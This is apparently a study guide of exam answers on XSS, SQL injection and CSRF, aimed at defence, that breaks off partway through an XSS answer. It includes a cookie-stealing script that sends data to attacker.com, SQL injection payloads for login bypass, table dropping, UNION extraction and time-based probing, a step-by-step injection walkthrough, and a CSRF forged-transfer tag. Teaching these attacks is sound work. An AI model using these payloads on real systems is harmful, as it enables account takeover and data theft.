   ![A cross-site scripting attack: the attacker's script is stored by the server and then served to other users' browsers, where it runs with the victim's session](images/xss-attack-gfg.webp)

   ***XSS** is the same mistake one layer up: untrusted input is written into the **page** instead of the query, so the attacker's `<script>` runs in the victim's browser and can steal the session cookie. Prevention: **output encoding** for the context, input validation, `HttpOnly` cookies, and a Content Security Policy. (Diagram: GeeksforGeeks, "Cross Site Scripting (XSS)".)*

## 3. What is Cross site scripting? Reflected XSS & stored XSS in terms of how the payload is delivered to the victim. *[RAKUB Assistant Network Engineer 05-06-2026]*

    Answer: Cross-Site Scripting (XSS) is a client-side code injection vulnerability where an attacker injects malicious scripts (usually JavaScript) into a trusted website, which then executes inside a victim's web browser.

    - Reflected XSS vs Stored XSS (Payload Delivery):

      Reflected XSS (Non-Persistent):
      - Payload Delivery: The malicious script is not stored on the server. Instead, it is delivered to the victim via a crafted URL link, email, or phishing message containing the payload in a query parameter.
      - Execution: When the victim clicks the link, the server reads the input from the HTTP request and reflects it immediately in the HTTP response page without proper sanitization. The victim's browser executes the script.
      - Scope: Affects only the individual victim who clicks the specifically crafted link.

      Stored XSS (Persistent):
      - Payload Delivery: The malicious script is permanently stored in the target application's database or server storage (e.g., in a comment box, user profile field, forum post, or message board).
      - Execution: When any victim visits the affected page, the server retrieves the stored script from the database and embeds it into the HTML page sent to the victim, executing automatically in their browser.
      - Scope: Affects any user who views the page containing the stored content, making it far more dangerous and widespread.

    - Primary Impact: Session hijacking via `document.cookie` theft, unauthorized actions, phishing form injection, and keystroke logging.
    - Prevention: Context-aware output encoding (HTML, JavaScript, URL encoding), strict input validation, and implementing a strong Content Security Policy (CSP).

   Where the payload is stored
   ![Stored cross-site scripting, where the malicious script is saved by the server and served to every visitor who views the page](images/xss-attack-gfg.webp)

   ***Stored (persistent) XSS** — the script is saved in the database (a comment, a profile field) and runs for **every** user who opens that page; the most dangerous kind. **Reflected XSS** — the script travels in the request itself, usually a crafted URL, and is echoed straight back in the response, so it only affects the one victim who clicks the link. A third kind, **DOM-based XSS**, never reaches the server at all: client-side JavaScript writes the untrusted value into the page. (Diagram: GeeksforGeeks, "Cross Site Scripting (XSS)".)*

## 4. Explain the vulnerability of SQL Injection. How can it be prevented? *[Combined Bank Officer (IT) 09.05.2026 debug it (ET: N/A)], [47th BCS Computer Science (971) (ET: BPSC)]*

Answer:

   The vulnerability
   - SQL injection exists when an application builds a SQL query by concatenating user input directly into the query string. The database cannot tell where the developer's instruction ends and the user's data begins, so specially crafted input becomes executable SQL.

   Classic example — login bypass
   ```sql
   -- Intended query
   SELECT * FROM users WHERE username = '<input>' AND password = '<input>'

   -- Attacker enters username:  ' OR '1'='1' --
   SELECT * FROM users WHERE username = '' OR '1'='1' --' AND password = ''
   ```
   - `'1'='1'` is always true and `--` comments out the password check, so the attacker logs in with no password at all.

   Types of SQL injection
   - Error-based — deliberately triggers database errors to reveal table and column names.
   - Union-based — uses `UNION SELECT` to pull data from other tables into the result set.
   - Blind boolean-based — infers data from whether the page behaves differently for true and false conditions.
   - Blind time-based — uses `SLEEP()` and measures response time to extract data one bit at a time.

   Impact
   - Authentication bypass, full database disclosure including password hashes and card data, data modification or deletion, privilege escalation, and in some setups OS command execution.

   Prevention
   - Prepared statements with bound parameters — the definitive fix:
   ```php
   $stmt = $pdo->prepare("SELECT * FROM users WHERE username = ? AND password = ?");
   $stmt->execute([$username, $password]);
   ```
   - Stored procedures with parameters, not dynamic SQL inside them.
   - Whitelist input validation — restrict to the expected type, length and character set.
   - Escape any input that genuinely cannot be parameterised, such as a table name chosen from a fixed allowed list.
   - Least privilege for the database account.
   - Generic error messages and detailed logging server-side only.
   - WAF and regular vulnerability scanning as defence in depth.

   Where the injection happens
   ![SQL injection: user input becomes executable SQL because the application concatenates it into the query](images/sql-injection-gfg.webp)

   *The vulnerability is **not in SQL** — it is in concatenating untrusted text into a query. A prepared statement sends the query shape and the data **separately**, so input can never change the structure of the statement, however it is written. That single change removes the whole class of attack. (Diagram: GeeksforGeeks, "SQL Injection".)*

## 5. What is SQL Injection? How to Prevent against SQL Injection Attacks? *[RAKUB Programmer (PO) 12.10.2021 CMPCT 853-854 (ET: N/A)], [RAKUB Maintenance Engineer (PO) 05.10.2021 CMPCT 857 (ET: N/A)], [Dhaka WASA Assistant Maintenance Engineer (Network) 04.07.2025 CMPCT 1439 (ET: BUET)], [46th BCS Computer Science (971) (ET: BPSC)]*

Answer: SQL injection is a web attack in which malicious SQL statements are inserted into an application's input fields and executed by the backend database, allowing an attacker to view, modify or delete data they should not be able to reach.

   Root cause
   - User input concatenated directly into a SQL string, so the database cannot distinguish the developer's command from the attacker's data.

   Example
   ```sql
   -- Vulnerable
   "SELECT * FROM users WHERE id = " + userInput

   -- Attacker input:  1; DROP TABLE users; --
   SELECT * FROM users WHERE id = 1; DROP TABLE users; --
   ```

   Prevention techniques

   1. Prepared statements / parameterised queries — the primary defence
   ```java
   PreparedStatement ps = conn.prepareStatement("SELECT * FROM users WHERE id = ?");
   ps.setInt(1, userId);
   ```
   - The SQL structure is fixed before the input is supplied, so input can never change the query's meaning.

   2. Stored procedures with parameters, avoiding dynamic SQL inside the procedure body.

   3. Input validation (whitelisting) — enforce type, length, format and allowed character set. Reject rather than sanitise where possible.

   4. Escaping special characters — only where parameterisation is genuinely impossible, and using the database driver's own escaping function.

   5. Principle of least privilege — the application's database account should have only the permissions it needs, never DROP or administrative rights.

   6. Generic error messages — never expose SQL errors, table names or stack traces to the user.

   7. ORM frameworks — Hibernate, Entity Framework and Django ORM generate parameterised queries by default.

   8. Web Application Firewall — blocks known injection patterns as an additional layer.

   9. Regular security testing — automated scanning and manual penetration testing, plus code review focused on query construction.

   - The single most important point: validation and escaping are secondary. Parameterised queries are the real fix, because they remove the possibility of input being interpreted as code at all.

   How the attack gets in
   ![An SQL injection attack passing malicious SQL through a web form into the database](images/sql-injection-gfg.webp)

   *Prevention, in the order that matters: **prepared statements with bound parameters**; **input validation** by whitelist; **stored procedures** that do not themselves concatenate; **least privilege** so the web user cannot DROP or read other schemas; **hide detailed error messages**, which otherwise hand the attacker the schema; and a **WAF** plus regular testing as defence in depth. (Diagram: GeeksforGeeks, "SQL Injection".)*

## 6. What is CSRF and XSS? *[DESCO Sub-Assistant Engineer 20.06.2025 CMPCT 1361 (ET: BUET)]*

Answer:

   XSS (Cross-Site Scripting)
   - Injecting malicious script into a web page so it runs in another user's browser.
   - The attacker STEALS data or hijacks the session by running code as the victim.
   - Types: stored, reflected, DOM-based.
   - Prevention: output encoding, input sanitisation, Content Security Policy, HttpOnly cookies.

   CSRF (Cross-Site Request Forgery)
   - Tricking a logged-in user's browser into performing an unwanted action on a site where they are authenticated.
   - The attacker does not steal anything — they cause the victim to ACT.
   - Prevention: CSRF tokens, SameSite cookies, Origin/Referer checking, re-authentication for sensitive operations.

   Key differences

   | Point | XSS | CSRF |
   |---|---|---|
   | What the attacker does | Runs their own script on the site | Makes the victim send a legitimate-looking request |
   | Requires the victim to be logged in | Not necessarily | Yes, essential |
   | Attacker sees the response | Yes | No — it is a blind, one-way attack |
   | Root cause | Untrusted input rendered as code | Server trusting the session cookie alone |
   | Main defence | Output encoding + CSP | CSRF token + SameSite cookie |
   | Scope of damage | Read AND write as the victim | Write only |

   - Relationship: XSS is the more severe of the two, because a successful XSS attack can bypass every CSRF defence by reading the token directly from the page.

   Two attacks that are often confused
   ![A CSRF attack, in which the victim's browser is tricked into sending an authenticated state-changing request](images/csrf-attack-gfg.webp)

   ***CSRF** makes the **victim's browser send a request** the victim did not intend — it exploits the site's trust in the user. **XSS** makes the **victim's browser run the attacker's script** — it exploits the user's trust in the site. CSRF needs no script injection at all; XSS, once present, defeats most CSRF defences, because the script can read the token. (Diagram: GeeksforGeeks, "Cross Site Request Forgery (CSRF)".)*

## 7. What is Cross site script and SQL injection? *[Islami Bank PLC Quality Assurance (QA) Engineer 14.03.2025 CMPCT 1333 (ET: BUET)]*

Answer:

   Cross-Site Scripting (XSS)
   - Injecting malicious JavaScript into a web page so that it executes in other users' browsers.
   - Three types: stored (saved in the database), reflected (returned in the response to a crafted URL), DOM-based (introduced by client-side JavaScript).
   - Impact: session cookie theft, account takeover, defacement, phishing.
   - Prevention: output encoding, input sanitisation, Content Security Policy, HttpOnly cookies.

   SQL Injection
   - Injecting malicious SQL into an input field so the database executes unintended commands.
   - Impact: authentication bypass, full data disclosure, data modification or deletion.
   - Prevention: parameterised queries, stored procedures, input validation, least-privilege database accounts.

   Comparison

   | Point | XSS | SQL Injection |
   |---|---|---|
   | Target | Another USER's browser | The SERVER's database |
   | Injected language | JavaScript / HTML | SQL |
   | Executes on | Client side | Server side |
   | Data at risk | Session cookies, user credentials, page content | The entire database |
   | Main prevention | Output encoding, CSP | Parameterised queries |

   - Both appear in the OWASP Top 10 and both have the same root cause: untrusted input being treated as code instead of data.

   Both in one picture
   ![SQL injection reaching the database through a web form](images/sql-injection-gfg.webp)

   ***SQL injection** targets the **database** — injected SQL changes the query. **XSS** targets other **users' browsers** — injected script runs in their session. Both come from the same root cause: untrusted input used without separating data from code. (Diagram: GeeksforGeeks, "SQL Injection".)*

   ![Cross-site scripting: the stored script runs in the browser of every user who views the page](images/xss-attack-gfg.webp)

   *Remember the targets: SQLi hits the server's data, XSS hits the other users. (Diagram: GeeksforGeeks, "Cross Site Scripting (XSS)".)*

## 8. What is CSRF attack? *[Islami Bank PLC Quality Assurance (QA) Engineer 14.03.2025 CMPCT 1333 (ET: BUET)]*

Answer: CSRF (Cross-Site Request Forgery) is an attack that tricks a logged-in user's browser into sending an unwanted, authenticated request to a website, so an action is performed without the user's knowledge or consent.

   Why it works
   - Browsers automatically attach the session cookie to every request to a site, regardless of which page triggered the request.
   - The server sees a valid session cookie and cannot tell that the user did not intend the action.

   How the attack proceeds
   ```
   CROSS-SITE REQUEST FORGERY (CSRF)

   1. The user logs in to bank.com. The browser now holds a valid session cookie.

   2. Without logging out, the user visits the attacker's page.

   3. That page contains a hidden form (or an <img> tag) that auto-submits:
           POST https://bank.com/transfer?to=attacker&amount=50000

   4. The BROWSER automatically attaches the bank.com cookie to that request,
      because cookies are sent on every request to that domain.

   5. bank.com sees a perfectly valid, authenticated request and executes it.

   The core problem: the server authenticates the BROWSER, not the USER'S INTENT.

   DEFENCE
     - A unique, unpredictable CSRF token in every state-changing form,
       checked on the server
     - SameSite=Strict or Lax on the session cookie
     - Re-authentication or an OTP for sensitive actions
     - Never use GET for an action that changes data
   ```

   Example
   ```html
   <!-- On the attacker's page -->
   <img src="https://bank.com/transfer?to=attacker&amount=50000">
   ```
   - Merely loading the attacker's page causes the victim's browser to send the transfer request with the victim's cookie attached.

   Prevention
   - CSRF token (synchroniser token) — the server embeds a random, unpredictable token in every form. A forged request from another site cannot know it. This is the primary defence.
   - SameSite cookie attribute — `SameSite=Strict` sends the cookie only for requests originating from the same site; `SameSite=Lax` allows it for top-level navigation only. This blocks most CSRF automatically.
   - Verify the Origin and Referer headers.
   - Re-authentication or OTP for sensitive actions such as fund transfer.
   - Use POST, not GET, for state-changing actions — a GET can be triggered by a simple `<img>` tag.
   - Double-submit cookie pattern where a token cannot be stored server-side.

   - Note: an XSS vulnerability defeats all CSRF protection, because injected script runs on the site itself and can simply read the token. XSS must be fixed first.

   The forged request
   ![A cross-site request forgery attack: a victim who is already logged in is tricked into sending a state-changing request that the server accepts as genuine](images/csrf-attack-gfg.webp)

   *CSRF abuses the fact that the browser attaches the session cookie **automatically** to every request to a site. The attacker gets the logged-in victim to load a page that silently submits a request — change the password, transfer money — and the server sees a perfectly authenticated request. Prevention: a per-session **anti-CSRF token** in every state-changing form, `SameSite` cookies, checking the Origin/Referer header, and re-authentication for sensitive actions. (Diagram: GeeksforGeeks, "Cross Site Request Forgery (CSRF)".)*

## 9. (b) Explain XSS and CSRF (how do you prevent these attacks). *[Titas Gas Assistant Engineer (CSE) 24.05.2024 CMPCT 415 (ET: BUET)]*

Answer:

   (a) XSS — Cross-Site Scripting
   - The attacker injects malicious JavaScript into a web page; when another user loads the page, the script runs in their browser with their session.

   Types
   - Stored XSS — the script is saved on the server (in a comment, profile field or forum post) and served to every visitor. The most dangerous.
   - Reflected XSS — the script travels in a crafted URL and is echoed back in the response. Requires the victim to click the link.
   - DOM-based XSS — client-side JavaScript writes untrusted data into the DOM without sanitising it.

   Prevention
   - Output encoding — encode data for the context it appears in (HTML body, attribute, JavaScript, URL). This is the primary fix.
   - Input sanitisation with a maintained library such as DOMPurify; never write your own filter.
   - Content Security Policy (CSP) — instruct the browser to run scripts only from approved sources, which blocks injected inline script.
   - HttpOnly cookies — prevents JavaScript from reading the session cookie.
   - Avoid `innerHTML`, `document.write()` and `eval()`; use `textContent`.
   - Use a framework with automatic escaping (React, Angular escape by default).

   (b) CSRF — Cross-Site Request Forgery
   - The attacker causes a logged-in victim's browser to submit an unwanted authenticated request, performing an action the victim never intended.

   Prevention
   - CSRF token — a random unpredictable value embedded in every state-changing form and verified server-side. An off-site attacker cannot guess it.
   - SameSite cookie attribute — `Strict` or `Lax` stops the browser attaching the session cookie to cross-site requests.
   - Check the Origin and Referer headers on state-changing requests.
   - Require re-authentication or an OTP for high-value operations such as fund transfers or password changes.
   - Never use GET for actions that change state, since a GET can be triggered by an image tag.

   - Ordering note: fix XSS FIRST. While an XSS hole exists, CSRF tokens provide no protection, because injected script can read the token straight from the page.

   The two, with their defences
   ![Cross-site request forgery: a logged-in victim is made to issue a request the attacker chose](images/csrf-attack-gfg.webp)

   ***XSS** — injected script runs in the victim's browser; stopped by output encoding, CSP and `HttpOnly` cookies. **CSRF** — a forged request rides the victim's existing session; stopped by anti-CSRF tokens, `SameSite=Strict` cookies, Origin checks and re-authentication on sensitive operations. (Diagram: GeeksforGeeks, "Cross Site Request Forgery (CSRF)".)*

## 10. Your bank wants to secure an e-banking online system and wants to configure a web server in your data center. What kind of tools and technology do you use for this? *[Combined Bank Assistant Maintenance Engineer/ Assistant Engineer (IT) 24.02.2024 CMPCT 309 (ET: BIBM)]*

Answer: A layered set of tools and technologies is needed, organised by where each control sits.

   (a) Network perimeter
   - Next-Generation Firewall (Palo Alto, FortiGate, Cisco Firepower) with integrated IPS.
   - DMZ architecture with dual firewalls — the web server in the DMZ, the database on the internal network.
   - DDoS protection — an on-premises appliance plus an upstream scrubbing service or CDN.
   - Load balancer (F5, HAProxy, Nginx) for availability and SSL offloading.

   (b) Web and application layer
   - Web Application Firewall (F5 ASM, Imperva, ModSecurity, Cloudflare WAF) with OWASP Top 10 rule sets.
   - Reverse proxy so the real application server is never directly exposed.
   - Web server — Apache or Nginx or IIS, hardened: unnecessary modules removed, directory listing disabled, server version banner suppressed.
   - TLS 1.2/1.3 with a certificate from a trusted CA, strong cipher suites, HSTS, and TLS 1.0/1.1 and weak ciphers disabled.

   (c) Authentication and access
   - Multi-factor authentication — OTP by SMS or an authenticator app, plus device binding.
   - Strong session management — Secure, HttpOnly, SameSite cookies, short timeouts, session regeneration on login.
   - Role-based access control and least privilege.
   - Privileged Access Management with session recording for administrators.

   (d) Data protection
   - Encryption at rest — TDE for the database, encrypted backups.
   - HSM (Hardware Security Module) for key storage and PIN operations.
   - Tokenisation of card data so the application never stores the PAN.
   - Data masking in test environments.

   (e) Monitoring and detection
   - SIEM (Splunk, QRadar, Wazuh) collecting logs from every layer.
   - IDS/IPS on a mirror port.
   - EDR on all servers.
   - File Integrity Monitoring to detect unauthorised changes to web content.
   - 24/7 SOC.

   (f) Development and testing
   - Secure SDLC with code review and secure coding standards.
   - SAST and DAST tools (SonarQube, Fortify, Burp Suite, OWASP ZAP).
   - Dependency scanning for vulnerable libraries.
   - Regular VAPT by an independent third party.

   (g) Availability and continuity
   - High availability cluster, DR site in a separate seismic zone, tested backups, and defined RTO/RPO.

   (h) Compliance
   - Bangladesh Bank ICT Security Guideline, PCI DSS for card data, and ISO 27001 as the governing framework.

## 11. What is SQL Injection attack? How it launched? *[Sylhet Gas Field Limited (SGFL) Assistant Engineer (IT) 2023 CMPCT 588 (ET: BUET)]*

Answer: SQL injection is an attack in which malicious SQL is inserted into an application's input, causing the database to execute commands the developer never intended.

   How it is launched — the attacker's process

   Step 1 — Find an injection point
   - Test every input that reaches the database: login forms, search boxes, URL parameters, cookies, HTTP headers.
   - Enter a single quote `'`. If the application returns a database error, the input is reaching the query unescaped.

   Step 2 — Confirm the vulnerability
   - Try a boolean test: `1' AND '1'='1` (page loads normally) versus `1' AND '1'='2` (page differs). A difference confirms injection.

   Step 3 — Determine the query structure
   - Use `ORDER BY 1`, `ORDER BY 2`, ... until an error appears, revealing the number of columns.

   Step 4 — Extract data
   - Union-based: `' UNION SELECT username, password FROM users --`
   - Error-based: force errors that print table and column names.
   - Blind boolean: infer one character at a time from whether the page changes.
   - Blind time-based: `' AND IF(1=1, SLEEP(5), 0) --` and measure the delay.

   Step 5 — Escalate
   - Read system tables to map the whole schema, extract password hashes, modify or delete records, or attempt OS command execution through features such as `xp_cmdshell`.

   Automated tools
   - sqlmap performs all of the above automatically, which is why even an unskilled attacker can exploit the vulnerability.

   Prevention
   - Parameterised queries, stored procedures, whitelist validation, least-privilege database accounts, generic error messages, and a WAF.

   Launching the attack
   ![SQL injection, where injected SQL in a form field changes the meaning of the application's query](images/sql-injection-gfg.webp)

   *It is launched wherever user input reaches a query: login forms, search boxes, URL parameters, cookies and HTTP headers. The attacker first probes with a single quote to provoke a database error, then uses `UNION SELECT` to read other tables, or boolean and time-delay tests when no output is visible (**blind SQLi**). (Diagram: GeeksforGeeks, "SQL Injection".)*

## 12. Write the difference types of Web application attacks? *[Ministry of Land Assistant Maintenance Engineer 2023 CMPCT 595 (ET: N/A)]*

Answer: The standard reference is the OWASP Top 10. The main web application attacks:

    Injection attacks
    - SQL Injection — malicious SQL executed by the database.
    - Command Injection — OS commands executed on the server.
    - LDAP / XML / NoSQL injection — the same idea against other interpreters.

    Client-side attacks
    - Cross-Site Scripting (XSS) — script runs in another user's browser. Stored, reflected and DOM-based.
    - Cross-Site Request Forgery (CSRF) — victim's browser is made to send an unwanted authenticated request.
    - Clickjacking — an invisible frame captures the victim's clicks.

    Authentication and session attacks
    - Broken authentication — weak password policy, no lockout, predictable session IDs.
    - Session hijacking — stealing a session cookie to impersonate a user.
    - Session fixation — forcing a known session ID on the victim.
    - Credential stuffing and brute force.

    Access control attacks
    - Insecure Direct Object Reference (IDOR) — changing `id=101` to `id=102` to read another user's record.
    - Privilege escalation — a normal user gaining administrative rights.
    - Directory traversal — `../../etc/passwd` to read files outside the web root.

    Configuration and design flaws
    - Security misconfiguration — default credentials, directory listing enabled, verbose errors.
    - Sensitive data exposure — data sent or stored unencrypted.
    - Vulnerable and outdated components — an unpatched library in the dependency tree.
    - Server-Side Request Forgery (SSRF) — the server is made to fetch a URL of the attacker's choosing.
    - File upload vulnerability — uploading a web shell.

    Availability attacks
    - DoS / DDoS against the application layer, and resource exhaustion through expensive queries.

    - Common root cause across most of them: trusting input, or trusting the client. Every one of these is prevented by validating on the server and never assuming the request came from your own page.

## 13. Write down the counter measure of SQL injection attack. *[BDCCL Assistant Manager (Cyber Security) 14.10.2022 CMPCT 753 (ET: N/A)]*

Answer: Countermeasures in order of effectiveness.

    1. Parameterised queries / prepared statements — the primary countermeasure
    ```java
    PreparedStatement ps = conn.prepareStatement(
        "SELECT * FROM accounts WHERE acc_no = ? AND pin = ?");
    ps.setString(1, accNo);
    ps.setString(2, pin);
    ```
    - The query structure is compiled before the data arrives, so input can never change its meaning. This eliminates the vulnerability rather than filtering it.

    2. Stored procedures
    - Predefined queries with parameters, provided the procedure itself does not build dynamic SQL internally.

    3. Input validation (whitelisting)
    - Enforce expected data type, length, format and character set. Reject invalid input rather than trying to clean it.

    4. Principle of least privilege
    - The application's database account should have only SELECT, INSERT and UPDATE on the tables it needs — never DROP, never DBA rights. This limits the damage even if injection succeeds.

    5. Escaping special characters
    - Only where parameterisation is genuinely impossible, using the database driver's own escaping function.

    6. Error handling
    - Show generic messages to users; log full details server-side. Detailed SQL errors are a roadmap for the attacker.

    7. Web Application Firewall
    - Blocks known injection patterns. A useful layer, but not a substitute for fixing the code.

    8. Use an ORM
    - Hibernate, Entity Framework and Django ORM generate parameterised queries by default.

    9. Regular testing
    - Automated scanning (sqlmap, OWASP ZAP), manual penetration testing, and code review focused on how queries are constructed.

    10. Keep the database and drivers patched, disable dangerous features such as `xp_cmdshell`, and monitor query logs for anomalies.

   The countermeasures
   ![SQL injection: untrusted input concatenated into a query lets the attacker read or change the database](images/sql-injection-gfg.webp)

   *Countermeasures worth listing: prepared statements, ORM with bound parameters, whitelist validation, escaping as a last resort only, least-privilege database users, disabling detailed SQL errors, WAF rules, and periodic penetration testing and code review. (Diagram: GeeksforGeeks, "SQL Injection".)*

## 14. Write two differences between SQL Injection and cross site scripting (XSS). *[BICIC Assistant Programmer 2022 CMPCT 630 (ET: BUET)]*

Answer: Two key differences:

    1. Target and execution location
    - SQL injection targets the SERVER's database. The malicious code executes on the server, inside the database engine.
    - XSS targets ANOTHER USER's browser. The malicious code executes on the client side, in the victim's browser.

    2. Language injected and what is compromised
    - SQL injection injects SQL, and compromises the DATA — the attacker can read, modify or delete the entire database.
    - XSS injects JavaScript or HTML, and compromises the USER — the attacker steals session cookies, credentials and acts as that user.

    Fuller comparison

    | Point | SQL Injection | XSS |
    |---|---|---|
    | Injected language | SQL | JavaScript / HTML |
    | Executes on | Server (database) | Client (victim's browser) |
    | Victim | The application and its data | Another user of the application |
    | Data at risk | Entire database | Session cookies, user data on the page |
    | Main prevention | Parameterised queries | Output encoding and CSP |
    | Severity | Usually critical — total data loss | High — account takeover |

    - Shared root cause: both arise from untrusted input being interpreted as code rather than data. The fix in both cases is to keep data and code strictly separate — parameterisation for SQL, encoding for HTML.

   Two clear differences
   ![An SQL injection attack passing crafted SQL into the application's database query](images/sql-injection-gfg.webp)

   ***Target** — SQLi attacks the database on the server; XSS attacks other users' browsers. **Payload** — SQLi injects SQL, XSS injects JavaScript. And the fixes differ accordingly: parameterised queries for one, output encoding for the other. (Diagram: GeeksforGeeks, "SQL Injection".)*

## 15. What is SQL injection? How to prevent it? *[SPCB Sub-Assistant Programmer 2022 CMPCT 738 (ET: N/A)]*

Answer: SQL injection is a vulnerability where an attacker inserts malicious SQL through a user input field, causing the database to run unintended commands. It occurs whenever user input is concatenated directly into a SQL query.

    Example
    ```sql
    -- Vulnerable login query
    SELECT * FROM users WHERE username='$user' AND password='$pass'

    -- Attacker enters username:  admin' --
    SELECT * FROM users WHERE username='admin' --' AND password=''
    ```
    - The `--` comments out the password check, so the attacker logs in as admin without a password.

    Prevention
    - Prepared statements with bound parameters — the definitive fix. Query structure is fixed before input arrives, so input can never alter it.
    - Stored procedures using parameters.
    - Whitelist input validation — accept only the expected type, length and characters.
    - Least-privilege database account — no DROP, no administrative rights, and only the tables the application needs.
    - Escape input only where parameterisation is impossible, using the driver's own escape function.
    - Generic error messages so database internals are never disclosed.
    - ORM frameworks that parameterise automatically.
    - Web Application Firewall and regular penetration testing as additional layers.

    - The order matters: parameterised queries first, everything else as defence in depth. Validation and WAF alone are not sufficient, because attackers routinely bypass filters.

   The mechanism and the cure
   ![An SQL injection attack through a vulnerable web form](images/sql-injection-gfg.webp)

   *SQL injection inserts SQL into an input field so that it executes as part of the query. Prevented by **parameterised queries**, input validation, least-privilege accounts, suppressed error details and a WAF. (Diagram: GeeksforGeeks, "SQL Injection".)*

## 16. What is Cross site script XSS and how can fix it? *[SPCB Sub-Assistant Programmer 2022 CMPCT 738 (ET: N/A)]*

Answer: XSS is a vulnerability that lets an attacker inject malicious script into a web page, which then executes in the browsers of other users who view that page, running with those users' privileges and session.

    Types
    - Stored (persistent) — the script is saved on the server, in a comment, profile or forum post, and served to every visitor. Most dangerous.
    - Reflected (non-persistent) — the script is included in a crafted URL and echoed back in the response. The victim must click the link.
    - DOM-based — client-side JavaScript inserts untrusted data into the DOM without sanitising it; the server never sees the payload.

    Example
    ```html
    <script>fetch('http://attacker.com/?c=' + document.cookie)</script>
    ```
    - Posted as a comment, this sends every reader's session cookie to the attacker.

    How to fix it

    1. Output encoding — the primary fix
    - Encode all untrusted data for the context in which it appears. In HTML, `<` becomes `&lt;` and `>` becomes `&gt;`, so the browser DISPLAYS the text instead of executing it.
    - Different contexts need different encoding: HTML body, HTML attribute, JavaScript, CSS and URL each have their own rules.

    2. Input validation and sanitisation
    - Whitelist what is allowed. For rich text, use a maintained sanitiser such as DOMPurify — never write your own filter.

    3. Content Security Policy (CSP)
    - An HTTP header telling the browser to execute scripts only from approved sources, which blocks injected inline script even if it gets through.

    4. HttpOnly and Secure cookies
    - `HttpOnly` prevents JavaScript from reading the session cookie, so even a successful XSS cannot steal the session.

    5. Safe DOM APIs
    - Use `textContent` instead of `innerHTML`; avoid `eval()` and `document.write()`.

    6. Use a framework with automatic escaping
    - React, Angular and Vue escape output by default. Disabling that (`dangerouslySetInnerHTML`) is where XSS usually re-enters.

    - Golden rule: never trust input, always encode output — and encode according to where the data will actually be placed.

   How the script gets in
   ![A cross-site scripting attack: the injected script is stored on the server and executed in other users' browsers](images/xss-attack-gfg.webp)

   *XSS puts the attacker's JavaScript into a page that other users load, so it runs **with their session**. Fixing it: **encode output** for the context it goes into (HTML body, attribute, JavaScript, URL — each needs a different encoding), validate input by whitelist, mark session cookies `HttpOnly` and `Secure`, apply a **Content Security Policy**, and use a templating engine that escapes by default. (Diagram: GeeksforGeeks, "Cross Site Scripting (XSS)".)*

## 17. What is SQL Injection? How can we protect web Application from SQL Injection attack? *[SPCBL Assistant Maintenance Engineer 20.11.2021 CMPCT 874 (ET: N/A)]*

Answer: SQL injection is a web application vulnerability in which an attacker submits crafted input containing SQL syntax, which the application concatenates into a query, causing the database to execute the attacker's commands.

    What an attacker can achieve
    - Bypass login without a password, read the entire database including password hashes, modify or delete records, escalate privileges, and in poorly configured systems execute operating system commands.

    How to protect a web application

    (a) Code level — the real fix
    - Use prepared statements with bound parameters everywhere. There should be no string concatenation of user input into SQL anywhere in the codebase.
    - Use stored procedures with parameters.
    - Use an ORM that parameterises by default.
    - Apply whitelist input validation on type, length and format.

    (b) Database level
    - Least privilege for the application account — no DDL rights, no administrative rights.
    - Separate accounts for read and write operations.
    - Disable dangerous stored procedures such as `xp_cmdshell`.
    - Keep the database engine patched.

    (c) Application configuration
    - Generic error pages — never expose SQL errors or stack traces.
    - Disable verbose debugging in production.
    - Encrypt sensitive columns so stolen data is less useful.

    (d) Perimeter and monitoring
    - Web Application Firewall with injection rule sets.
    - Database activity monitoring to alert on unusual query patterns.
    - Centralised logging into a SIEM.

    (e) Process
    - Secure coding standards and mandatory code review.
    - SAST and DAST in the build pipeline.
    - Regular independent VAPT.
    - Developer training — this vulnerability persists because developers keep writing concatenated queries.

    - Summary: SQL injection is completely preventable at the code level. Every other control is damage limitation for the cases the code missed.

   Protecting the application
   ![An SQL injection attack reaching the database through a web application's query](images/sql-injection-gfg.webp)

   *Protection is layered: the **code** uses prepared statements; the **database account** has only the rights it needs; the **errors** reveal nothing; the **WAF** blocks known patterns; and the **tests** look for it on every release. Only the first is a real fix — the rest reduce the damage if the first is forgotten somewhere. (Diagram: GeeksforGeeks, "SQL Injection".)*

## 18. What is SQL injection? How many ways to prevent it? *[Bangladesh Television Assistant Programmer 2019 CMPCT 1064 (ET: N/A)]*

Answer: SQL injection is a code injection attack in which malicious SQL statements are inserted into an application's input fields and then executed by the backend database, allowing unauthorised access to or manipulation of data.

    Ways to prevent it — eight main methods

    1. Prepared statements (parameterised queries) — the most effective. The SQL structure is fixed before user data is bound, so input can never be interpreted as code.

    2. Stored procedures — predefined queries taking parameters, provided no dynamic SQL is built inside them.

    3. Input validation (whitelisting) — accept only the expected data type, length, format and character set; reject everything else.

    4. Escaping user input — using the database driver's own escape function, for the rare case where parameterisation is impossible.

    5. Least privilege — the application's database account should hold only the minimum rights, never DROP or DBA privileges.

    6. Proper error handling — generic messages to the user, full details logged server-side only.

    7. ORM frameworks — Hibernate, Entity Framework, Django ORM and similar generate parameterised SQL automatically.

    8. Web Application Firewall and regular testing — a WAF blocks known injection patterns, and VAPT plus automated scanning finds what code review missed.

    - Additional supporting measures: keep the database patched, disable dangerous features such as `xp_cmdshell`, encrypt sensitive columns, and monitor database activity for anomalous queries.
    - The essential point: methods 1 and 2 eliminate the vulnerability; the rest reduce the damage if it slips through.

   Ways to prevent it
   ![SQL injection through a vulnerable input field](images/sql-injection-gfg.webp)

   *Six ways, from strongest down: parameterised queries, stored procedures written safely, whitelist input validation, escaping special characters, least-privilege accounts, and a web application firewall. (Diagram: GeeksforGeeks, "SQL Injection".)*

## 19. (খ) Cross Site Scripting (XSS) বলতে কী বোঝায়? এর হাত থেকে রক্ষা পাওয়ার পদ্ধতিগুলো লিখুন। *[16th NTRCA Lecturer (ICT) (ICT): 2019 CMPCT 1090 (ET: N/A)]*

Answer:

    (a) What XSS means
    - Cross-Site Scripting is a web vulnerability in which an attacker injects malicious script (usually JavaScript) into a web page. When another user loads that page, the script executes in THEIR browser, with their session and their privileges.
    - The application is the delivery vehicle; the victim is another user of the site.

    Types
    - Stored XSS — the payload is saved on the server and served to everyone who views the page.
    - Reflected XSS — the payload is in a crafted URL and echoed back in the response.
    - DOM-based XSS — client-side JavaScript writes untrusted data into the page.

    What an attacker gains
    - Session cookie theft leading to account takeover, keylogging, defacement, redirecting users to phishing sites, and performing actions as the victim.

    (b) Protection methods

    - Output encoding — the primary defence. Encode every piece of untrusted data before rendering it, according to its context (HTML body, attribute, JavaScript, URL). `<script>` becomes `&lt;script&gt;` and is displayed rather than executed.
